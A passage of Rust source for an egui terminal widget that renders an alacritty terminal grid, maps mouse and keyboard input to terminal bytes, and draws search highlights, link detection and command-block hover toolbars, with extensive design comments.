//! Terminal widget: renders a TermBackend and translates egui input into
//! VT byte sequences. Adapted from egui_term (MIT), rewritten to render from
//! `Term::renderable_content()` (visible cells only — no grid clone per frame)
//! with a per-glyph galley cache and pixel-snapped cell metrics.

use alacritty_terminal::grid::Dimensions;
use alacritty_terminal::index::{Column as GridColumn, Line as GridLine, Point as GridPoint};
use alacritty_terminal::selection::SelectionType;
use alacritty_terminal::term::cell::{Flags, LineLength};
use alacritty_terminal::term::search::{Match, RegexIter, RegexSearch};
use alacritty_terminal::term::TermMode;
use alacritty_terminal::vte::ansi::{Color, CursorShape, NamedColor};
use egui::epaint::RectShape;
use egui::{
    Color32, CornerRadius, FontId, Key, MouseWheelUnit, PointerButton, Pos2, Rect, Response, Sense,
    Shape, Stroke, StrokeKind, Ui, Vec2,
};

use super::glyph_cache::{GlyphCache, GlyphKey};
use super::bindings::{BindingAction, BindingsLayout, InputKind};
use super::term_backend::{MouseButton, TermBackend};
use crate::state::BlockRec;

/// The Ctrl+hover / Ctrl+click URL pattern (alacritty's hint regex shape).
/// Lives here so the unit tests exercise the EXACT production pattern.
pub(crate) const URL_REGEX: &str =
    r#"(https://|http://|file://|mailto:|git://|ssh:|ftp://)[^\u{0000}-\u{001F}\u{007F}-\u{009F}<>"\s{-}\^⟨⟩`]+"#;

/// Padding between the terminal card edge and the character grid (T8 / D31).
/// The right side is tighter so the floating scrollbar sits in it.
pub const PAD_L: f32 = 12.0;
pub const PAD_T: f32 = 12.0;
pub const PAD_R: f32 = 8.0;
pub const PAD_B: f32 = 12.0;

/// Usable grid size for a given outer widget size (drives cols/rows math).
pub fn grid_inner_size(outer: Vec2) -> Vec2 {
    Vec2::new(
        (outer.x - PAD_L - PAD_R).max(0.0),
        (outer.y - PAD_T - PAD_B).max(0.0),
    )
}

fn grid_inner_rect(outer: Rect) -> Rect {
    Rect::from_min_max(
        Pos2::new(outer.min.x + PAD_L, outer.min.y + PAD_T),
        Pos2::new(outer.max.x - PAD_R, outer.max.y - PAD_B),
    )
}

/// Vertical shift of the character grid inside the padded grid rect.
///
/// The committed grid height can disagree with the live card height: by the
/// sub-cell remainder in steady state, by whole rows while a drag-resize
/// waits on the throttled PTY commit. Rendering top-anchored turns that
/// difference into a dead band under the prompt that snaps shut on commit.
/// Instead, pre-apply the shift alacritty's resize will make, so the commit
/// lands with no visible movement:
///  • taller viewport: `grow_lines` pulls rows from scrollback — a full
///    screen stays flush with the bottom edge; whatever scrollback can't
///    fill renders as background ABOVE the content (never a dead band
///    between the content and the strip — the restore-void fix);
///  • shorter viewport: `shrink_lines` clips blank rows under the cursor
///    first, then scrolls up only enough to keep the cursor on screen.
///
/// ONE formula for both signs (the restore-void fix made this uniform):
/// pin the last meaningful row — the grid bottom minus the dead tail of
/// blank rows below the cursor (plus the covered prompt row and its
/// pre-prompt blanks) — to the viewport's bottom edge. Positive shift =
/// content shorter than the viewport, pinned down with scrollback (or
/// plain background) above; negative = content taller, scrolled up just
/// enough to keep the cursor visible. Both match what the next resize
/// commit produces, so the commit lands with no visible movement.
fn content_y_offset(backend: &TermBackend, avail_h: f32, cover_line: Option<i32>) -> f32 {
    let cell_h = backend.size.cell_height.max(1.0);
    let grid = backend.term.grid();
    let slack = avail_h - backend.size.rows as f32 * cell_h;
    // Alt-screen apps (claude, vim) own their absolute layout — never shift
    // a TUI frame, whatever its blank shape (only keep the cursor visible
    // while a shrink commit is pending). This gate used to be an ACCIDENT
    // of the old history cap below (the alt grid has no scrollback, so
    // `min(history_px)` zeroed the shift); the cap is gone, so the gate
    // must be explicit.
    if backend.mode().contains(TermMode::ALT_SCREEN) {
        let cursor_bottom = (grid.cursor.point.line.0 + 1) as f32 * cell_h;
        return (avail_h - cursor_bottom).min(0.0);
    }
    // Continuity fill: consecutive blank live rows below the cursor are dead
    // space — a fresh post-restore screen is one prompt line and ~40 of them.
    // Shift the content down over that emptiness and let scrollback show
    // above (drawn by render's history pass), so a reopen reads like the
    // session never went away: old output filling the card, prompt at the
    // bottom. Purely presentational; grid state and VT coordinates untouched,
    // and the shift melts away as real output fills the rows.
    let rows = backend.size.rows as i32;
    let cur = grid.cursor.point.line.0;
    let mut blank_tail = 0i32;
    let mut reached_cursor = true;
    for line in ((cur + 1).max(0)..rows).rev() {
        if grid[GridLine(line)].line_length().0 == 0 {
            blank_tail += 1;
        } else {
            reached_cursor = false;
            break;
        }
    }
    // Static-input extension (INV-PIN acceptance): when the current-prompt
    // cover blanks the cursor row, that row AND the shell's own pre-prompt
    // blank rows above it (Format-Table's trailing blank + PS 5.1's blank
    // before the prompt) are visually dead too — the last VISIBLE row of
    // output pins flush above the strip instead of floating over a 3-6 row
    // void. Gated on the cover being GRANTED this frame (drop-don't-drift:
    // a raw prompt renders with the honest gap) and on everything below the
    // cursor being blank (content below the prompt is real and stays put).
    //
    // Spacer covers (empty-Enter rows) deliberately do NOT count as blank
    // here (supersedes the original static-input rule): they are the
    // spacing the user just ASKED for — retiring them into the fill made
    // every empty Enter a visual no-op (the "can't do blank enter for line
    // spacing" field regression). The walk stops at the first spacer row,
    // so each empty Enter leaves one visible blank-covered row above the
    // lane, exactly like a newline in a plain terminal.
    if reached_cursor && cover_line == Some(cur) && cur >= 0 {
        blank_tail += 1; // the blanked prompt row itself
        for line in (0..cur).rev() {
            if grid[GridLine(line)].line_length().0 == 0 {
                blank_tail += 1;
            } else {
                break;
            }
        }
    }
    // UNCAPPED (the restore-void fix): the fill used to clamp at
    // `history_size * cell_h` — "shift only what scrollback can supply".
    // That top-anchored every short-history terminal, and the composer's
    // current-prompt cover still blanked the prompt row, so a restored
    // session rendered as banner at the TOP, a screen-sized void, and the
    // strip at the bottom (the field screenshots: PS "Shell · alice 2" and
    // the ssh terminal that looked completely empty). Restores hit this
    // hardest BECAUSE the seam dedupe works: it eats the stacked duplicate
    // banners/prompts and leaves almost no history to "supply" the fill.
    // The cap protected nothing: the history paint pass stops at the top of
    // scrollback and leaves background above (term_view render), selection
    // mapping clamps at -history (selection_point), and the resize no-jump
    // invariant holds uncapped (the assert_no_jump suite). Content pins to
    // the bottom edge — "everything pins to bottom", one anchor mode —
    // and any leftover space renders ABOVE the content, never between the
    // content and the composer strip.
    //
    // `slack + blank_tail` IS the unified pin: avail − (rows − dead)·cell_h,
    // for both signs (a pending shrink commit lands with the same shape).
    // The max() keeps the cursor from leaving the viewport TOP in the one
    // shape where pinning would push it out — a high cursor with a
    // taller-than-viewport run of real content below it (mid shrink-drag).
    (slack + blank_tail as f32 * cell_h).max(-(cur.max(0) as f32) * cell_h)
}

// NOTE (design revision, user-mandated): every terminal — hooked or not —
// renders BOTTOM-PINNED via the continuity fill above, one consistent anchor
// mode. An earlier pass suppressed the fill for composer-driven terminals to
// kill "upward flicker on submit", but that top-anchored the boot view (prompt
// at the top, void below, history hidden above — rejected: "i want everything
// to pin to bottom"). The flicker was never the pin — it was the EASED fill
// retirement animating content while output landed; the fill now snaps
// frame-synchronized with the content change (see `show`), so rows march up
// rigidly like normal terminal scrolling.

// Shared palette tokens (mod.rs / theme section): never redeclared here, so
// a palette refinement reaches the toolbar, pill, chips and tooltips too.
use super::{
    ACCENT, DANGER, HOVER_T, OV_HOVER, SURFACE_2, SURFACE_3, TEXT, TEXT_FAINT, TEXT_MUTED,
    TEXT_SECONDARY,
};

const SEL_OVERLAY: Color32 = Color32::from_rgba_premultiplied(31, 33, 64, 64);
// Search highlights (V4): all matches faint, the current match stronger.
// ACCENT (0x7C,0x83,0xFF) premultiplied at a=90 / a=170. The old values had
// blue ABOVE alpha (103 > 90, 197 > 170) — not valid premultiplied colour,
// so the blend ADDED light: an over-bright blue glow behind the matches.
// final-c: the OTHER matches are a neutral wash (white at ~20%), not a
// faint accent — an indigo tint under red `error:` text read as muddy
// red-on-pink. Every matched glyph renders in TEXT (`search_glyph`), so a
// match stays readable whatever its ANSI colour; the current one keeps the
// accent.
const SEARCH_HL: Color32 = Color32::from_rgba_premultiplied(52, 52, 52, 52);
const SEARCH_CURRENT: Color32 = Color32::from_rgba_premultiplied(83, 87, 170, 170);

/// final-c (pure): a matched cell's glyph colour — the default text colour
/// on either search wash (ANSI red/blue on a tinted fill lost its contrast);
/// every other cell keeps its own.
fn search_glyph(fg: Color32, hit: bool) -> Color32 {
    if hit {
        TEXT
    } else {
        fg
    }
}

// Block chrome (P2, restyled for the seamless doctrine): NO lines at rest —
// success is completely quiet (the absence of red IS the success state) and
// a block's bounds appear only as a faint hover tint behind its rows.
// Premultiplied consts (from_rgba_unmultiplied is not a const fn):
// white @ a=10, DANGER (0xFF,0x5C,0x6C) @ a=140 / a=26. (The tint was a=7:
// a 7-level shift that many panels simply don't show — the hover band is
// the block's only bounds cue, so it must actually be seen. Still faint.)
const HOVER_TINT: Color32 = Color32::from_rgba_premultiplied(10, 10, 10, 10);
/// How far the hover tint bleeds left of column 0 (inside PAD_L, clear of
/// the failure gutter at PAD_L-3..PAD_L-6 from the grid edge).
const HOVER_TINT_BLEED: f32 = 5.0;
/// Failure gutter stripe width, and its left inset inside the padding.
const GUTTER_W: f32 = 3.0;
const GUTTER_INSET: f32 = 3.0;
const DANGER_GUTTER: Color32 = Color32::from_rgba_premultiplied(140, 51, 59, 140);
const CHIP_BG: Color32 = Color32::from_rgba_premultiplied(26, 9, 11, 26);


/// Everything the widget needs to draw + interact with blocks (P2).
/// None ⇒ zero block work anywhere in the widget.
pub struct BlockViewCtx<'a> {
    /// Sorted by start_off (the App store keeps it that way).
    pub recs: &'a [BlockRec],
    /// App-evaluated Re-run gate (running + no open block + not alt-screen).
    pub can_rerun: bool,
}

/// Block actions the App must execute (they need IPC / store access).
/// CopyCmd + Jump are handled entirely in-widget.
pub enum BlockAction {
    CopyOutput(u64),
    Rerun(u64),
}

#[derive(Clone, Copy, PartialEq)]
enum BlockBtn {
    CopyCmd,
    CopyOutput,
    Rerun,
    Jump,
}

/// Hover toolbar layout for the block under the pointer — manual painter
/// chrome + manual hit-testing, exactly like the jump pill (real egui Buttons
/// would steal the grid's keyboard focus for a frame per click, and
/// process_input consumes RAW events so widget hit-order can't protect
/// selection anyway).
struct HoveredBlock {
    start_off: u64,
    /// Anchor line (grid space) — the Jump target.
    line: i32,
    /// Exclusive end bound (grid space) — the hover-reveal tint's extent.
    end_bound: i32,
    toolbar: Rect,
    btns: [(Rect, BlockBtn); 4],
    rerun_enabled: bool,
    caption: String,
    /// "exit N" for a FAILED block (non-zero exit), painted in DANGER ahead
    /// of the caption: the toolbar sits where the block's exit chip would,
    /// so the hovered block's chip folds into the toolbar instead of being
    /// half-covered by it.
    exit_label: Option<String>,
}

#[derive(Clone, Default)]
struct ViewState {
    dragging: bool,
    scroll_accum: f32,
    /// Fractional `MouseWheelUnit::Line` remainder (see the wheel arm).
    line_accum: f32,
    mouse_grid: GridPoint,
    /// Cache of the ctrl-hover URL match, keyed by (cell, display_offset) so we
    /// don't rerun the regex every frame while the mouse is still.
    link_key: Option<(GridPoint, usize, u64)>,
    link_match: Option<Match>,
    /// A primary press began inside the block toolbar (P2): the release is a
    /// toolbar click, and selection/mouse-report never see either event.
    toolbar_press: Option<Pos2>,
    /// A scrollbar-thumb drag is live: pointer-y offset from the thumb's top
    /// at grab time (UX MEDIUM-7). Consumes pointer events like toolbar_press
    /// so a thumb drag never starts a selection.
    scrollbar_drag: Option<f32>,
    /// S5 (hover-only chrome): the display offset the scrollbar last saw,
    /// and when (egui time) it last changed — a scroll shows the thumb for
    /// `SCROLLBAR_LINGER` seconds even with the pointer elsewhere.
    sb_offset: usize,
    sb_scrolled_at: Option<f64>,
    /// A primary press began inside the jump-to-bottom pill: the release is
    /// the jump click, and selection/mouse-report never see either event
    /// (LOW-10 — the pill used to let the press fall through and clear the
    /// selection).
    pill_press: bool,
    /// A Ctrl+press landed on a resolved link (QOL §6.5): press AND release
    /// are consumed for the link open — mouse-report forwarding and the
    /// selection machine never see either event (an app must never receive
    /// the release of a press it never got).
    link_press: bool,
    /// A plain (unshifted) primary press over a MOUSE_MODE app (the
    /// mouse-first copy fix): the press is NOT forwarded at press time — a
    /// drag becomes a LOCAL selection, and only a zero-travel click delivers
    /// the press+release pair to the app, together, at release time. Holds
    /// the press cell for that deferred report, plus the press position (click vs
    /// drag is decided by pointer travel) and the press modifiers.
    deferred_click: Option<(GridPoint, Pos2, egui::Modifiers)>,
    /// The Secondary press's forwarding verdict, latched at press so the
    /// release always matches it (an app must never see a release for a
    /// press it never got, nor lose the release of one it did get when a
    /// selection appears/dies in between).
    rclick_forward: bool,
    /// Same latch for the middle button: a press forwarded to a MOUSE_MODE
    /// app must get its release, wherever the pointer is by then.
    mclick_forward: bool,
    /// Dwell-tooltip state for the toolbar buttons: (button index, hover t0).
    tip: Option<(u8, f64)>,
    /// The jump-flash instant last animated, so a new jump snaps alpha to 1.
    flash_seen: Option<std::time::Instant>,
    /// The hover chrome (tint + toolbar) was showing last frame: its fade-in
    /// restarts only when it appears from nothing, never when the pointer
    /// moves block to block (that would flicker the toolbar per block).
    hover_shown: bool,
    /// Last frame's toolbar (block start_off, rect): a pointer on it keeps
    /// that block hovered (see hovered_block_layout).
    toolbar_pin: Option<(u64, Rect)>,
    /// Press-side multi-click tracking for word/line selection: (press time,
    /// press position, click count 1..=3). egui only reports double/triple
    /// clicks at RELEASE, so a press-time check never saw them.
    last_press: Option<(f64, Pos2, u8)>,
    /// A toolbar copy button was just clicked: (button index, time) — the
    /// tooltip says "Copied" for a moment (mouse-first click feedback).
    copied: Option<(u8, f64)>,
    /// The backend this widget state last rendered (address): a terminal
    /// switch resets the per-terminal transients riding the shared id.
    last_backend: usize,
}

/// What the widget wants the app to do after this frame.
#[derive(Default)]
pub struct TermViewOutput {
    /// Bytes to ship to the daemon as terminal input.
    pub write: Vec<u8>,
    /// A block action that needs App-level access (IPC / rerun gate).
    pub block: Option<BlockAction>,
    /// The screen rect of the composer-covered prompt row (P3): the caller
    /// asked for `cover_line` and the row was at rest and on-screen, so the
    /// theme background was painted over it (shell prompt + hollow cursor
    /// hidden) and the composer may draw its own prompt there. None ⇒ no
    /// cover this frame — everything rendered exactly as the raw terminal.
    pub cover: Option<Rect>,
    /// The grid line the current-prompt cover keeps OUT OF VIEW this frame
    /// — the row copy must synthesize as blank (`cur_blank_line`). Unlike
    /// `cover`, this includes the steady state where the bottom pin
    /// (`content_y_offset`) retires the blanked prompt row just below the
    /// bottom edge: nothing is painted there (`cover` is None), yet the
    /// raw `PS …>` / `root@host:~#` row is still never shown — and keying
    /// copy synthesis on `cover` made Select All + Copy leak it.
    pub blanked_line: Option<i32>,
    /// QOL §3.4: a right-click was forwarded to a MOUSE_MODE app this frame —
    /// the caller must NOT open the context menu for it ("menu wins unless
    /// the app captures"; Shift overrides the capture).
    pub rclick_forwarded: bool,
    /// QOL §6.1: middle-click released over the grid outside MOUSE_MODE —
    /// the caller pastes the clipboard through the mode router.
    pub middle_paste: bool,
    /// QOL §5: a raw-grid paste tripped the safety gate (non-bracketed +
    /// multi-line/huge) — nothing was written; the caller shows the
    /// ConfirmPaste modal with this text.
    pub paste_pending: Option<String>,
    /// A primary press or release this frame was consumed by the view's
    /// own chrome — a block-toolbar button (Copy command is handled in
    /// here, so it leaves no `block`), the jump-to-bottom pill, the
    /// scrollbar, a Ctrl+click link open. The response still reports a
    /// click; the caller must not treat it as a click on the terminal
    /// body (e.g. relaunching a dead terminal).
    pub chrome_click: bool,
}

/// Persistent scratch shape buffers for `render`: one set shared across all
/// terminals, owned by App next to the GlyphCache. On a large grid the text
/// bucket alone holds thousands of shapes — regrowing seven Vecs from empty
/// every streaming frame was repeated realloc+memmove. Each render drains
/// every bucket into the painter (compose-pass order preserved), so the
/// buffers are always empty between frames, only the capacity persists.
#[derive(Default)]
pub struct RenderScratch {
    bg: Vec<Shape>,
    sel: Vec<Shape>,
    search: Vec<Shape>,
    deco: Vec<Shape>,
    cursor: Vec<Shape>,
    text: Vec<Shape>,
    chips: Vec<Shape>,
}

/// Per-frame view options (QOL): the small prefs/presentation bundle so the
/// `show` parameter list stops creeping.
#[derive(Default)]
pub struct ViewOpts {
    /// §6.2: copy the selection at every selection-commit edge.
    pub copy_on_select: bool,
    /// §5: the paste-safety gate is armed (Prefs.paste_warn).
    pub paste_warn: bool,
    /// §4.7: an OS drag hovers the window (or an ssh refusal lingers) —
    /// paint the accent wash + this centered label over the grid.
    pub drop_label: Option<String>,
    /// Sleep-freeze: the terminal is presented Asleep (or the sub-second
    /// Sleeping transient) — paint the subtle whole-grid dim wash over the
    /// frozen frame. See `asleep_wash` (central.rs) for the gate.
    pub asleep: bool,
    /// final-a: the composer's upward editor has grown over the grid's last
    /// rows: the content rides up by this many px so the newest output stays
    /// above the editor instead of under it. Display only (no PTY change).
    pub lift: f32,
}

/// The asleep wash's strength: subtle by directive — the frozen frame stays
/// first-class readable; the wash only cools it. 40/255 ≈ 16% black.
const ASLEEP_DIM_ALPHA: u8 = 40;

#[allow(clippy::too_many_arguments)]
pub fn show(
    ui: &mut Ui,
    backend: &mut TermBackend,
    bindings: &BindingsLayout,
    font: FontId,
    focused: bool,
    url_regex: &mut RegexSearch,
    glyphs: &mut GlyphCache,
    scratch: &mut RenderScratch,
    ppp: f32,
    search_regex: Option<&mut RegexSearch>,
    current_match: Option<Match>,
    blocks: Option<BlockViewCtx<'_>>,
    cover_line: Option<i32>,
    opts: ViewOpts,
) -> (Response, TermViewOutput) {
    let mut out = TermViewOutput::default();

    let size = ui.available_size();
    let (response, painter) = ui.allocate_painter(size, Sense::click_and_drag());
    let grid_rect = grid_inner_rect(response.rect);
    let widget_id = response.id;
    // Where the character grid actually sits inside the padded rect: shifted
    // so the throttled resize commit lands with no visible movement (see
    // content_y_offset). Mouse→cell mapping and glyph placement must agree,
    // so both use this rect; card chrome (scrollbar, jump pill) stays on
    // grid_rect. The shift is NEVER animated: when k output rows land in a
    // frame, the fill retires by exactly k rows in that same frame, so the
    // motion IS the content motion — rows march up rigidly like normal
    // terminal scrolling. Any easing here detaches the prompt row (and the
    // composer cover riding it) from the grid for the ease duration — the
    // user-confirmed "falling motion is slow" / "upward flicker" bugs.
    let raw_shift = content_y_offset(backend, grid_rect.height(), cover_line) - opts.lift.max(0.0);
    // The shift changed this frame: the cursor must SNAP to its
    // content-relative row this frame too (its own 0.07s lerp would lag the
    // instant content move and strand it in the void, R2).
    let prev_raw: Option<f32> = ui.memory(|m| m.data.get_temp(widget_id.with("cont_raw")));
    let shift_moving = prev_raw.is_some_and(|p| (raw_shift - p).abs() > 0.5);
    ui.memory_mut(|m| m.data.insert_temp(widget_id.with("cont_raw"), raw_shift));
    let shift = raw_shift;
    let content_rect = grid_rect.translate(Vec2::new(0.0, shift));
    let mut vs = ui.memory(|m| {
        m.data
            .get_temp::<ViewState>(widget_id)
            .unwrap_or_default()
    });
    // Every terminal renders through the SAME widget id (one card slot), so
    // a terminal switch must reset the per-terminal transients riding it:
    // a half-accumulated wheel, a cached link, a tooltip timer, a multi-
    // click streak — and the cursor must snap, not glide over from the
    // previous terminal's cell.
    let backend_key = std::ptr::from_ref::<TermBackend>(backend) as usize;
    let switched = vs.last_backend != backend_key;
    if switched {
        vs = ViewState {
            last_backend: backend_key,
            ..ViewState::default()
        };
    }

    // Re-request only when focus is actually elsewhere: egui's request_focus
    // fires interrupt_ime() even on an already-focused widget, which tears down
    // and rebuilds the IME association every painted frame (a per-frame marshal
    // to the window thread, and a live CJK-composition kill on any repaint).
    if focused && !response.has_focus() {
        response.request_focus();
    }
    // While the grid has focus, Tab must reach the shell (not cycle egui
    // widget focus), arrows must not walk widgets, and Escape must not
    // surrender focus — each of those otherwise costs a keystroke and a
    // frame of lost typing.
    ui.memory_mut(|m| {
        m.set_focus_lock_filter(
            widget_id,
            egui::EventFilter {
                tab: true,
                horizontal_arrows: true,
                vertical_arrows: true,
                escape: true,
            },
        );
    });

    // Jump-to-bottom pill clicks are handled in process_input (press-consumed
    // like the block toolbar, so they can't clear a selection — LOW-10).
    let display_offset = backend.term.grid().display_offset();

    // ── Journal-block chrome gate (P2). ONE boolean guarantees hookless
    // sessions (blocks=None), alt-screen, stale tracking, and Claude/cmd
    // sessions all take exactly the pre-P2 render path.
    let blocks_active = blocks.is_some()
        && !backend.mode().contains(TermMode::ALT_SCREEN)
        && backend
            .block_feed
            .as_ref()
            .is_some_and(|f| !f.stale && !f.anchors.is_empty());
    let bctx = if blocks_active { blocks.as_ref() } else { None };
    // Layout BEFORE process_input (which may consume the press), render after.
    // Only a pointer that is actually ON the grid's layer hovers a block: one
    // resting on a floating surface above it (the sidebar flyout, a popup)
    // must not light the block underneath or raise its toolbar.
    let block_pointer = ui.ctx().pointer_latest_pos().filter(|p| {
        ui.ctx()
            .layer_id_at(*p)
            .is_none_or(|l| l == ui.layer_id())
    });
    let chrome = bctx.and_then(|b| {
        hovered_block_layout(
            &painter,
            backend,
            b,
            grid_rect,
            content_rect,
            block_pointer,
            vs.dragging,
            vs.toolbar_pin,
        )
    });
    vs.toolbar_pin = chrome.as_ref().map(|c| (c.start_off, c.toolbar));

    process_input(
        &response,
        backend,
        bindings,
        &mut vs,
        &mut out,
        content_rect,
        grid_rect,
        url_regex,
        chrome.as_ref(),
        bctx,
        &opts,
        cover_line,
    );

    // Lost-release safety (restored-render fix): a drag whose release never
    // reached us (Alt+Tab / focus loss mid-drag — egui sends no
    // PointerButton-up afterwards) left `vs.dragging` latched TRUE, and
    // every subsequent buttonless hover kept EXTENDING the selection — huge
    // "navy slab" selections the user never made, immortal on idle restored
    // sessions (no output ever clears them). Same class for a stranded
    // scrollbar drag / pill press. The release handlers above already ran,
    // so when the primary button is up here these flags can only be stale.
    if !ui.input(|i| i.pointer.primary_down()) {
        vs.dragging = false;
        vs.scrollbar_drag = None;
        vs.pill_press = false;
        vs.link_press = false;
        vs.deferred_click = None;
        vs.toolbar_press = None;
    }
    // r2-07 (wired at the round-2 integration): while the user's drag is in
    // progress, output never clears the selection (`clear_live_selection_on_
    // output`). This is the one point per frame where `vs.dragging` is final
    // (input processed, a lost release already un-held above).
    backend.selection_held = vs.dragging;
    // Same class for a stranded right-click-forward latch (release lost to
    // focus loss / pointer leaving the grid mid-press): the app already
    // missed the release — never let the latch leak onto a future press.
    if !ui.input(|i| i.pointer.button_down(PointerButton::Secondary)) {
        vs.rclick_forward = false;
    }
    if !ui.input(|i| i.pointer.button_down(PointerButton::Middle)) {
        vs.mclick_forward = false;
    }

    // Resolve the ctrl-hover link once per (cell, offset), reusing app regex.
    // Covered rows are SUPPRESSED (QOL §6.5): the hit-test reads GRID text
    // while the row paints synthesized `❯ cwd cmd` — a column-mismatched
    // underline/click there is a wrong-cover-class bug (refuse over guess;
    // the raw view stays reachable — covers drop under selection).
    let ctrl_held = ui.input(|i| i.modifiers.command_only());
    let hovered_link = if ctrl_held && ui.rect_contains_pointer(grid_rect) {
        // feed_gen: output landing under a STILL pointer (a streaming log
        // scrolling the URL away) must re-resolve, or the stale match kept
        // its underline + hand cursor over whatever text replaced it.
        let key = (vs.mouse_grid, display_offset, backend.feed_gen);
        if vs.link_key != Some(key) {
            vs.link_key = Some(key);
            vs.link_match = regex_match_at(backend, vs.mouse_grid, url_regex);
        }
        vs.link_match
            .clone()
            .filter(|m| !link_covered(backend, m, cover_line))
    } else {
        vs.link_key = None;
        vs.link_match = None;
        None
    };
    // Pointer shape says what a press will do: an I-beam over selectable
    // text (not over a mouse-capturing app, unless Shift makes the drag
    // local), the plain arrow over the floating chrome and scrollbar lane
    // (its buttons/pill raise the hand themselves in render).
    if response.hovered() {
        if let Some(p) = ui.ctx().pointer_latest_pos() {
            let shift = ui.input(|i| i.modifiers.shift);
            let icon = if vs.scrollbar_drag.is_some()
                || on_overlay_chrome(backend, grid_rect, chrome.as_ref(), p)
            {
                egui::CursorIcon::Default
            } else if !backend.mode().intersects(TermMode::MOUSE_MODE) || shift {
                egui::CursorIcon::Text
            } else {
                egui::CursorIcon::Default
            };
            ui.ctx().set_cursor_icon(icon);
        }
    }
    // The one unlinked-looking affordance used to be the underline alone —
    // the pointer now says "clickable" too (QOL §6.5).
    if hovered_link.is_some() {
        ui.ctx().set_cursor_icon(egui::CursorIcon::PointingHand);
    }

    // Visible search matches to highlight (V4). Collected before the render
    // borrow of `backend` begins.
    let search_matches: Vec<Match> = match search_regex {
        Some(re) => visible_regex_match_iter(backend, re).collect(),
        None => Vec::new(),
    };

    out.cover = render(
        &painter,
        content_rect,
        grid_rect,
        backend,
        font,
        hovered_link,
        glyphs,
        scratch,
        ppp,
        focused,
        widget_id,
        &search_matches,
        current_match,
        bctx,
        chrome.as_ref(),
        &mut vs,
        cover_line,
        shift_moving || switched,
    );
    // The cover row is either painted over (`out.cover`) or entirely out of
    // the viewport (render paints any row that overlaps it at all) — the
    // bottom pin parks it just under the bottom edge at every settled
    // prompt. Both ways the raw prompt is never on screen.
    out.blanked_line = cover_line;

    // ── Asleep dim wash (sleep-freeze): one subtle whole-grid darkening
    // while the terminal is presented Asleep/Sleeping, so a glance reads
    // "not live" without costing the frozen frame its readability (the moon
    // + dimmed name carry the state; this only cools the pixels). A single
    // rect_filled — no strokes, no banner, no icon (doctrine).
    if opts.asleep {
        painter.with_clip_rect(grid_rect).rect_filled(
            grid_rect,
            CornerRadius::ZERO,
            Color32::from_black_alpha(ASLEEP_DIM_ALPHA),
        );
    }

    // ── Drop-target wash (QOL §4.7): a whole-surface accent tint + one
    // centered text line while an OS drag hovers (or an ssh refusal
    // lingers). Painted OVER everything — it is the top wash; no strokes,
    // no panel, no icon (doctrine). The label doubles as the preview and
    // the refusal surface.
    if let Some(label) = &opts.drop_label {
        let p = painter.with_clip_rect(grid_rect);
        p.rect_filled(grid_rect, CornerRadius::ZERO, ACCENT.gamma_multiply(0.06));
        let g = p.layout_no_wrap(label.clone(), FontId::proportional(13.0), TEXT_MUTED);
        p.galley(
            Pos2::new(
                grid_rect.center().x - g.size().x / 2.0,
                grid_rect.center().y - g.size().y / 2.0,
            ),
            g,
            TEXT_MUTED,
        );
    }

    // ── Grid IME intent (B3). winit DISABLES the window's IME association at
    // creation on Windows, and egui-winit re-enables it only while some
    // widget publishes `output.ime` — which natively only TextEdit does. So
    // without this, no WM_IME_* event is ever synthesized while the grid has
    // focus: CJK composition can never open over a TUI/raw session and the
    // `Event::Ime(Commit)` arm in process_input is dead code. Publishing
    // while the grid owns focus keeps IME enabled and positions the
    // candidate window at the terminal cursor cell (alacritty behavior).
    // Preedit stays unhandled — composition is invisible until commit, but
    // the OS candidate window still renders at the published rect. No
    // collision with TextEdits: focus is exclusive, so at most one widget
    // publishes IME intent per frame.
    if response.has_focus() {
        let cell_w = backend.size.cell_width.max(1.0);
        let cell_h = backend.size.cell_height.max(1.0);
        let grid = backend.term.grid();
        let cur = grid.cursor.point;
        let line = (cur.line.0 + grid.display_offset() as i32) as f32;
        // Clamped into the grid: scrolled back, the live cursor row is far
        // below the view and the candidate window followed it off-screen.
        let cursor_rect = Rect::from_min_size(
            Pos2::new(
                (content_rect.min.x + cell_w * cur.column.0 as f32)
                    .clamp(grid_rect.min.x, (grid_rect.max.x - cell_w).max(grid_rect.min.x)),
                (content_rect.min.y + cell_h * line)
                    .clamp(grid_rect.min.y, (grid_rect.max.y - cell_h).max(grid_rect.min.y)),
            ),
            Vec2::new(cell_w, cell_h),
        );
        ui.ctx().output_mut(|o| {
            o.ime = Some(egui::output::IMEOutput {
                rect: grid_rect,
                cursor_rect,
                should_interrupt_composition: false,
            });
        });
    }

    ui.memory_mut(|m| m.data.insert_temp(widget_id, vs));
    (response, out)
}

/// QOL §6.5: any row of a link match painted as a cover this frame (the
/// armed/hold prompt cover or a healthy presentational cover) suppresses the
/// link — grid columns mean nothing against synthesized galleys.
fn link_covered(backend: &TermBackend, m: &Match, cover_line: Option<i32>) -> bool {
    let (lo, hi) = (m.start().line.0, m.end().line.0);
    if cover_line.is_some_and(|l| l >= lo && l <= hi) {
        return true;
    }
    !backend.healthy_covers_in(lo, hi).is_empty()
}

/// Format a block duration (§11.6): "412 ms", "3.4 s", "2m 05s".
pub fn fmt_duration(ms: u64) -> String {
    if ms < 1000 {
        format!("{ms} ms")
    } else if ms < 60_000 {
        format!("{:.1} s", ms as f64 / 1000.0)
    } else {
        format!("{}m {:02}s", ms / 60_000, (ms % 60_000) / 1000)
    }
}

/// End-row bound for a CLOSED block's failure chrome (gutter stripe / hover
/// span): the block's own `end_line` if known, else the next anchor's start
/// row. NEVER the live cursor row — a completed block does not extend to the
/// terminal's live bottom, and a cursor-based bound is scroll-invariant, so it
/// dragged the stripe across the viewport on scroll (the "bleed" field bug).
/// `None` means the bound is unresolved (end_line unknown AND no successor
/// anchor): callers draw the exit chip alone / restrict hover to the command
/// row, and it self-heals once the successor anchor or 133;B lands.
fn failure_end_bound(end_line: Option<i32>, next: Option<i32>) -> Option<i32> {
    end_line.or(next)
}

/// final-c (pure): pull a failed block's stripe end (exclusive) up over the
/// rows below its output that are not output — blank rows, and a stale
/// bare prompt (a row that is a prompt-shaped prefix of the block's own
/// command row: `PS C:\x>` under `PS C:\x> .\test.ps1`). Bounded: a long
/// run of genuinely blank output keeps the rest of its stripe.
fn clamp_failure_end(line: i32, end: i32, cmd_row: &str, row: impl Fn(i32) -> String) -> i32 {
    let mut e = end;
    for _ in 0..8 {
        if e <= line + 1 {
            break;
        }
        let t = row(e - 1);
        let t = t.trim_end();
        let stale_prompt = t.ends_with(['>', '$', '#', '%']) && cmd_row.starts_with(t);
        if !(t.is_empty() || stale_prompt) {
            break;
        }
        e -= 1;
    }
    e
}

/// A grid row's text (NULs as spaces, wide spacers skipped), empty for a
/// row outside the grid.
